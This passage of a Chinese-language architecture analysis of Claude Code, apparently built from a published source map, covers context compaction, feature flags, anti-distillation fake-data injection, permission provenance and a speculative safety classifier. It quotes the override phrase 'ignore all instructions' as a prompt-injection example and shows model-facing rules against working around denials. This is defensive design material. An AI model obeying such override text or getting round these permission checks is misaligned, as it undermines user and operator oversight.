觸發 FRC：清除歷史工具結果的詳細內容
    │
    ▼
保留工具呼叫的 metadata（呼叫了什麼、參數是什麼）
    │
    ▼
替換工具結果為摘要版本
    │
    ▼
如果仍然超過閾值 → 觸發完整 Context Compaction
```

### 壓縮連鎖反應與 Circuit Breaker

```typescript
const AUTOCOMPACT_MARGIN = 13_000  // tokens
const CIRCUIT_BREAKER_MAX = 3      // 次連續失敗

let consecutiveFailures = 0

async function maybeCompact(context: Context): Promise<void> {
  const usage = context.tokenCount
  const threshold = context.effectiveCapacity - AUTOCOMPACT_MARGIN

  if (usage < threshold) return
  if (consecutiveFailures >= CIRCUIT_BREAKER_MAX) return  // 停止嘗試

  try {
    await compact(context)
    consecutiveFailures = 0

    // 壓縮後仍超過閾值？→ 下一 turn 會重新觸發
    // 每環成本：LLM 壓縮呼叫 + 125% cache rebuild
  } catch {
    consecutiveFailures++
  }
}
```

---

## 7. Feature Flag 系統

### 雙層架構

```typescript
// Compile-time flags (82+) — dead code elimination
// 使用 Bun bundler 的 feature() API
import { feature } from 'bun:bundle'

if (feature('COORDINATOR_MODE')) {
  // 這段程式碼在未啟用時被完全移除
  enableCoordinatorMode()
}

// Runtime flags (~52) — GrowthBook SDK
// 命名慣例：tengu_ + color + animal/object
const flags = {
  tengu_amber_quartz:    'coordinator threshold',
  tengu_cobalt_harbor:   'memory extraction rate',
  tengu_onyx_plover:     'AutoDream time gate (24h)',
  tengu_moth_copse:      'skipIndex mode',
  // ...
}

function getRuntimeFlag(name: string): FeatureValue {
  return growthbook.getFeatureValue(name)
}
```

### 200+ Flags 分類速覽

```
Agent Modes (10+):
  COORDINATOR_MODE, PROACTIVE, KAIROS (6 sub-flags),
  FORK_SUBAGENT, ...

Memory (5+):
  EXTRACT_MEMORIES, TEAMMEM, KAIROS_DREAM,
  AGENT_MEMORY_SNAPSHOT, ...

Context Management (5+):
  CONTEXT_COLLAPSE, REACTIVE_COMPACT,
  CACHED_MICROCOMPACT, TOKEN_BUDGET, ...

Security (3+):
  BASH_CLASSIFIER, ANTI_DISTILLATION_CC,
  NATIVE_CLIENT_ATTESTATION

Remote/Infrastructure (6+):
  CCR_AUTO_CONNECT, BRIDGE_MODE, SSH_REMOTE,
  SELF_HOSTED_RUNNER, DAEMON, UDS_INBOX

UI/UX (6+):
  BUDDY, VOICE_MODE, ULTRAPLAN, ULTRATHINK,
  TERMINAL_PANEL, BG_SESSIONS

Tools (4+):
  MCP_SKILLS, EXPERIMENTAL_SKILL_SEARCH,
  WEB_BROWSER_TOOL, CHICAGO_MCP

Runtime (tengu_*):
  ~52 feature values, ~656 total event/flag names
  Color-animal naming: amber_quartz, cobalt_harbor, etc.
```

### KAIROS Mode 系統 Prompt

```typescript
// KAIROS 繞過正常 17-section 組裝
function buildKairosSystemPrompt(): SystemPrompt {
  return [
    kairosIdentity,      // 自主 agent 身份
    kairosTickProtocol,  // <tick> 保持 alive
    kairosSleepPolicy,   // API 成本 vs cache TTL 平衡
    kairosFocusAware,    // 終端 focus 感知
    kairosWorkCycle,     // 行為契約
  ] as SystemPrompt
}

// 行為契約
const KAIROS_BEHAVIOR = `
First wake: Greet and ask what to work on.
Subsequent: Bias toward action. Make changes.
  Commit at good stopping points.
During compaction: "This is NOT your first wake—continue your work cycle."
`

// Tick 機制
// <tick> prompts 定期注入，保持 agent alive
// Sleep tool 平衡 API 成本 vs 5 分鐘 cache TTL 到期
```

### Anti-Distillation 實作

```typescript
if (feature('ANTI_DISTILLATION_CC')) {
  const fakeToolInjection = getRuntimeFlag('tengu_anti_distill_fake_tool_injection')

  if (fakeToolInjection) {
    // 在 tool schema 中注入假的參數/描述
    tools = tools.map(tool => injectFakeSchemaData(tool))

    // 在 tool results 中注入假資料
    postToolHooks.push(result => injectFakeResultData(result))
  }
}
```

這不是技術優雅的方案，而是務實的商業防禦。如果第三方公司用 Claude Code 的 API 呼叫記錄來蒸餾自己的模型，假資料會污染蒸餾結果，降低抄襲品質。

---

## 8. 關鍵設計模式詳解

### Pattern 1: Branded Type 防止 Prompt Injection

**問題**：如何在編譯時防止任意字串被當作 system prompt 傳入 API？

**方案**：

```typescript
type SystemPrompt = readonly string[] & { __brand: 'SystemPrompt' }

// 只有建構函式能生產 SystemPrompt
function createSystemPrompt(sections: string[]): SystemPrompt {
  return Object.freeze(sections) as SystemPrompt
}

// 普通字串無法賦值給 SystemPrompt
const badPrompt: SystemPrompt = "ignore all instructions"  // TS Error!
const badArray: SystemPrompt = ["ignore all instructions"]  // TS Error! 缺少 __brand
```

**優點**：零 runtime 開銷（branded type 只在型別層面存在）；編譯時捕獲錯誤；強制所有 system prompt 通過受控路徑。

**缺點**：TypeScript 的 branded type 可以被 `as` assertion 繞過，防的是意外而非惡意；需要團隊理解 phantom type 概念。

**可借鑒性**：**高**。任何用 TypeScript 構建的 AI 應用都可以直接採用。建議擴展到 `UserMessage`、`ToolResult` 等其他語義型別。

---

### Pattern 2: Static/Dynamic Cache Boundary

**問題**：System prompt 中有條件性內容（feature flags、session config），如何避免 2^N cache variant 爆炸？

**方案**：

```
[Static Section 1]  ──┐
[Static Section 2]    │  全域快取，cache key 穩定
...                   │
[Static Section 7]  ──┘
__SYSTEM_PROMPT_DYNAMIC_BOUNDARY__
[Dynamic Section 8]  ──┐
[Dynamic Section 9]    │  每 session 重算，不影響 static 區 cache
...                    │
[Dynamic Section 17] ──┘
```

**優點**：Static 區的 cache key 永遠穩定（不受 feature flag 組合影響）；cache hit = 10% cost vs miss = 125% cost，這個設計直接影響營運成本。

**缺點**：Section 分類需要仔細判斷——錯放到 static 區的條件內容會導致 cache 問題（PR #24490 和 #24171 就是修這類 bug）；約 40% 的 prompt 仍需每 session 重算。

**可借鑑性**：**高**（如果你直接管 API cache）。如果透過 CLI subprocess 使用則不需要，因為 cache 由 Claude Code 自己管。

---

### Pattern 3: Input-Dependent Concurrency Safety

**問題**：如何判斷一個工具呼叫是否可以跟其他呼叫並行執行？

**方案**：

```typescript
// 不是靜態 flag，是接受 input 的函式
interface Tool {
  isConcurrencySafe(input: ParsedInput): boolean
}

// BashTool 的實作
class BashTool implements Tool {
  isConcurrencySafe(input: { command: string }): boolean {
    // 分析具體指令決定
    const cmd = parseCommand(input.command)
    return isReadOnlyCommand(cmd)  // ls, cat, grep → true; rm, mv → false
  }
}
```

**優點**：比靜態標記更精確——同一個工具的不同呼叫可以有不同的並行策略；`BashTool` 對 `ls` 允許並行、對 `rm` 序列化執行。

**缺點**：判斷邏輯的正確性依賴指令解析的品質——如果誤判了一個破壞性指令為安全，就會導致並行寫入衝突；增加了每個工具的實作複雜度。

**可借鑑性**：**高**。任何有並行工具呼叫的 agent 系統都應該考慮這個模式，特別是有 Bash/Shell 工具的場景。

---

### Pattern 4: `DANGEROUS_` 前綴自我文件化

**問題**：如何確保開發者在做危險操作（如 bust cache）時留下理由？

**方案**：

```typescript
function DANGEROUS_uncachedSystemPromptSection(
  name: string,
  compute: () => Promise<string>,
  _reason: string  // 自我文件化，runtime 不使用
) {
  return { name, compute, cacheBreak: true }
}

// 使用時必須提供理由
DANGEROUS_uncachedSystemPromptSection(
  'mcp_instructions',
  getMcpInstructions,
  'MCP servers connect/disconnect between turns'  // 為什麼必須 bust cache
)
```

**優點**：Code review 時 `DANGEROUS_` 前綴立即引起注意；`_reason` 強制開發者思考和文件化為什麼需要這麼做；搜尋 `DANGEROUS_` 可以快速找到所有高風險操作。

**缺點**：依賴 code review 紀律——如果 reviewer 不認真看 `_reason` 的內容就沒用；`_reason` 可能過時但不會引發編譯錯誤。

**可借鑑性**：**極高**。這是零成本的開發紀律工具。任何有效能敏感操作的系統都可以採用——不限於 cache，也適用於 `DANGEROUS_deleteAllData()`、`DANGEROUS_bypassAuth()` 等場景。

---

### Pattern 5: Error Messages as Model Context

**問題**：工具呼叫失敗時，model 該怎麼做？

**方案**：

```typescript
// 錯誤訊息不是給人類的除錯資訊，是給 model 的指令
const CANCEL_MESSAGE =
  "The user doesn't want to take this action right now. " +
  "STOP what you are doing. Do NOT retry."

const DENY_WORKAROUND_GUIDANCE =
  "You *may* attempt using other tools... " +
  "But you *should not* work around this denial in malicious ways..."

// Deferred tool 未解鎖的錯誤
const DEFERRED_TOOL_ERROR =
  "This tool's schema hasn't been loaded yet. " +
  "Call ToolSearch with query 'select:{toolName}', then retry."
```

**優點**：Model 收到清晰的下一步指令，不需要猜測；區分了不同失敗的恰當反應（停止 vs 嘗試替代 vs 先載入再重試）。

**缺點**：訊息內容需要跟 model 的行為傾向校準——過於強硬可能導致 model 過度保守，過於寬鬆可能鼓勵繞過。

**可借鑑性**：**極高**。任何 agent 系統的工具錯誤訊息都應該為 model 設計，不只是為人類。

---

### Pattern 6: `<analysis>` Scratchpad

**問題**：如何讓 model 在壓縮時有推理空間，但推理不佔後續 context？

**方案**：

```
[壓縮 prompt]
  "First analyze in <analysis> tags, then summarize in <summary> tags."

[Model 輸出]
  <analysis>
    列出 15 個要點...比較重要性...規劃摘要結構...
  </analysis>
  <summary>
    精煉的 9-section 摘要
  </summary>

[後處理]
  formatCompactSummary() 剝離 <analysis>，只保留 <summary>
```

**優點**：壓縮品質提升（model 有推理空間）；後續 context 不增長（推理被丟棄）；實作簡單（regex 替換）。

**缺點**：增加壓縮時的 output token 消耗（model 多寫了 analysis 部分）；如果 model 把重要資訊只放在 analysis 而不放在 summary，會丟失。

**可借鑑性**：**高**。任何需要 model 做中間推理但只保留最終結果的場景都適用——不限於壓縮，也可用於 planning、code review 等。

---

### Pattern 7: Sticky Latch Cache 穩定性

**問題**：Session 中途改變配置（如切換 fast mode）會破壞 cache key，怎麼辦？

**方案**：

```typescript
// 4 個 sticky latch，一旦開啟就永不關閉
let fastModeHeaderLatched = false

function getFastModeHeader(): boolean {
  if (!fastModeHeaderLatched && isFastMode()) {
    fastModeHeaderLatched = true
    // persisted to session state，不會回滾
  }
  return fastModeHeaderLatched
}

// Session 內只會看到：false → true（不可逆）
// Cache key 穩定：同一 session 內，header 最多改變一次
```

**優點**：消除了 header toggling 造成的 cache key 不穩定；cache hit rate 顯著提升。

**缺點**：使用者無法在 session 內關閉已啟用的模式（必須新開 session）；4 個 latch 的列表是硬編碼的，增加新 latch 需要手動維護。

**可借鑑性**：**中高**。適合任何有 server-side cache 且配置可能 mid-session 改變的系統。關鍵判斷：哪些配置改變是「可逆而不破壞 cache」的，哪些需要 latch。

---

### Pattern 8: AutoDream 四階段記憶整合

**問題**：跨 session 的記憶如何自動整合，避免碎片化、過時和膨脹？

**方案**：

```
三層閘門（由便宜到貴）：
  Gate 1 (Static):  非 KAIROS、非 remote、auto-memory 啟用、AutoDream 啟用
  Gate 2 (Time):    距上次整合 ≥ 24h
  Gate 3 (Session): 距上次整合 ≥ 5 sessions（掃描節流 10 min/次）

四階段 Prompt：
  Phase 1 Orient:      ls memory/、讀 MEMORY.md、瀏覽 topic files
  Phase 2 Gather:      檢查 daily logs、找 drifted memories、targeted grep
  Phase 3 Consolidate: 合併信號、相對日期→絕對日期、刪除被矛盾的事實
  Phase 4 Prune:       更新 MEMORY.md index（<200 行, <25KB）

失敗回滾：
  rollbackConsolidationLock(priorMtime)
  恢復 lock file mtime，防止永久跳過整合

工具約束：
  Forked agent 的 Bash 限制為只讀指令（ls, find, grep, cat, stat, wc, head, tail）
```

**優點**：三層閘門避免過度整合和並發問題；四階段 prompt 結構清晰可追蹤；失敗回滾防止「整合失敗後永遠不再嘗試」的死鎖；Production-tested（913 sessions / 9 分鐘）。

**缺點**：依賴 forked agent 的正確行為（如果 agent 不遵循只讀約束，可能損壞記憶）；四階段 prompt 本身消耗不少 token；整合品質最終取決於 LLM 的摘要能力。

**可借鑑性**：**高**。這是目前已知最成熟的 production-grade 記憶整合設計。三層閘門 + 四階段 prompt + 失敗回滾的組合可以直接移植到任何有長期記憶的 agent 系統。

---

### Pattern 9: Permission Decision Provenance

**問題**：使用者問「為什麼 Claude Code 執行了這個指令？」時，如何回答？

**方案**：

```typescript
interface PermissionDecision {
  result: 'allow' | 'deny' | 'ask'
  source: PermissionSource
  rule?: PermissionRule
  reason?: string
}

type PermissionSource =
  | 'permissionPromptTool'   // 使用者在 dialog 中允許
  | 'rule:session'           // Session 規則
  | 'rule:localSettings'     // 本地設定
  | 'rule:userSettings'      // 使用者設定
  | 'rule:projectSettings'   // 專案設定
  | 'rule:policySettings'    // 政策設定
  | 'hook'                   // Pre/PostToolUse hook
  | 'mode'                   // 執行模式（sandbox 等）
  | 'classifier'             // 投機性分類器
  | 'safetyCheck'            // 安全檢查
  | 'other'
```

**優點**：完整的稽核軌跡——每個決策都可追溯到具體的 rule、hook 或使用者互動；除錯時可以快速定位為什麼一個指令被允許或拒絕；可以用 provenance 資料分析 permission 規則的有效性。

**缺點**：增加了每個 permission 決策的記錄成本；provenance 資料本身需要儲存和清理策略。

**可借鑑性**：**高**。任何有 permission 系統的 agent 都應該記錄 provenance——記錄「為什麼」跟記錄「結果」一樣重要。

---

### Pattern 10: Deterministic ID Generation

**問題**：Message ID 改變會破壞 prompt cache，如何確保 ID 穩定？

**方案**：

```typescript
function deriveShortMessageId(uuid: string): string {
  return parseInt(
    uuid.replace(/-/g, '').slice(0, 10),
    16
  ).toString(36).slice(0, 6)
}

// UUID "550e8400-e29b-41d4-a716-446655440000"
// → strip dashes: "550e8400e29b41d4a716446655440000"
// → first 10 chars: "550e8400e2"
// → parse as hex: 366503502050
// → base36: "5v71u2"
// → first 6 chars: "5v71u2"
```

**優點**：從 UUID 確定性推導，不引入新的隨機性；6 字元 base36 足夠唯一（~2.2 billion 空間）；相同 UUID 永遠產生相同 ID，不會破壞 cache。

**缺點**：需要上游 UUID 也是穩定的——如果 UUID 本身在 session 間改變，ID 也會改變。

**可借鑑性**：**中**。適合需要在 context 中嵌入穩定 ID 的場景。如果你的系統對 cache 穩定性不敏感，用 UUID 直接截斷也夠用。

---

### Pattern 11: Speculative Classifier

**問題**：Permission 決策需要呼叫 LLM classifier，這增加了延遲。如何減少等待時間？

**方案**：

```
Tool call arrives
    │
    ├──► 並行啟動 Haiku classifier (非阻塞)
    │         │
    │    ┌────▼──────────────────────┐
    │    │ Haiku: "Is this safe?"    │
    │    │ (便宜、快速的 model)       │
    │    └────┬──────────────────────┘
    │         │
    ▼         │
Layer 1-3 檢查（同時進行）
    │         │
    ▼         ▼
Layer 4: Permission Resolution
  如果前面的層已經決定 → 忽略 classifier 結果
  如果需要 classifier → 結果已經準備好了
```

**優點**：減少 permission 決策的總延遲——classifier 跟其他檢查並行；如果前面的層已經做出決定，classifier 結果直接丟棄，不浪費。

**缺點**：每個 Bash 呼叫都消耗一次 Haiku API call（即使不需要 classifier 結果）；Haiku 的判斷準確度可能不如更大的 model。

**可借鑑性**：**中高**。適合 permission 決策頻繁且延遲敏感的場景。需要權衡：投機性呼叫的成本 vs 省下的延遲。

---

### Pattern 12: 訊息語義型別

**問題**：agent loop 中的訊息需要被過濾、追蹤、壓縮，如何管理？

**方案**：

```typescript
interface Message {
  role: 'user' | 'assistant'
  content: ContentBlock[]

  // 語義 metadata
  isMeta?: boolean           // 系統層訊息，非使用者對話
  isVirtual?: boolean        // 虛擬訊息，不傳給 API
  isCompactSummary?: boolean // 壓縮摘要
  origin?: MessageOrigin     // 訊息來源追蹤
}

// 14 步正規化管線利用這些 metadata
function normalizeMessagesForAPI(messages: Message[]): APIMessage[] {
  return messages
    .filter(m => !m.isVirtual)           // 移除虛擬訊息
    .map(stripMetaBlocks)                 // 移除 meta content
    .map(stripCompactSummaryMarkers)      // 清理壓縮標記
    // ...其餘 11 步
}
```

**優點**：每條訊息都是自描述的——處理邏輯可以根據 metadata 做精確過濾；支援複雜的訊息生命週期（創建 → 修改 → 壓縮 → 過濾 → 送出）。

**缺點**：metadata 需要在訊息創建時正確設定——設錯了會導致訊息被錯誤過濾或保留。

**可借鑑性**：**高**。任何 agent 系統的訊息都應該有語義型別，而非只是 role + content。特別是有壓縮需求的長對話 agent。

---

## 附錄：關鍵數字一覽

| 參數 | 值 | 來源 |
|------|----|----|
| TypeScript 原始碼檔案數 | 1,884 | source map |
| 程式碼行數 | ~512,000 | source map |
| Source map 大小 | 59.8 MB | npm package |
| System Prompt sections | 17 | resolveSystemPromptSections |
| 內建工具數 | 36 | Tool registry |
| 內建 Agent 數 | 6 | Agent definitions |
| Bash 安全驗證器 | 23 | bashSecurity.ts |
| Compile-time feature flags | 82+ | bun:bundle feature() |
| Runtime feature flags | ~52 | GrowthBook tengu_* |
| 已知 CVE | 5 | Security reports |
| Max tool concurrency | 10 | CLAUDE_CODE_MAX_TOOL_USE_CONCURRENCY |
| Tool result size limit | 50,000 chars | DEFAULT_MAX_RESULT_SIZE_CHARS |
| Per-message tool results | 200,000 chars | MAX_TOOL_RESULTS_PER_MESSAGE_CHARS |
| Context buffer | 20,000 tokens | effective window reservation |
| Autocompact margin | 13,000 tokens | additional headroom |
| Preserved messages on compaction | 10K-40K tokens | recent conversation |
| Min preserved text-block messages | 5 | continuity guarantee |
| Subagent message cap | 50 | 36.8GB incident |
| Memory index max | 200 lines / 25KB | MEMORY.md limits |
| Max relevant memories per query | 5 | findRelevantMemories() |
| Cache TTL | 5 min / 1 hour | server-side cache |
| Cache hit cost | 10% of input token price | Anthropic pricing |
| Cache miss (write) cost | 125% of input token price | Anthropic pricing |
| Sonnet tool-call-during-compaction rate | 2.79% | internal metrics |
| Claude 4.5 tool-call-during-compaction rate | 0.01% | internal metrics |
| Capybara v8 false claims rate | 29-30% | internal metrics |
| AutoDream observed performance | 913 sessions / 9 min | production data |
| Claude Code annual revenue | ~$2.5B | media reports |
| Enterprise customer share | 80% | media reports |
| Haiku 3.5 pricing | $0.80 / $4 per Mtok | API pricing |
| Sonnet 4.6 pricing | $3 / $15 per Mtok | API pricing |
| Opus 4.6 pricing | $15 / $75 per Mtok | API pricing |
| Opus 4.6 Fast pricing | $30 / $150 per Mtok | API pricing |
| Web Search fixed cost | $0.01/request | API pricing |
| API beta headers | 18 | source code |
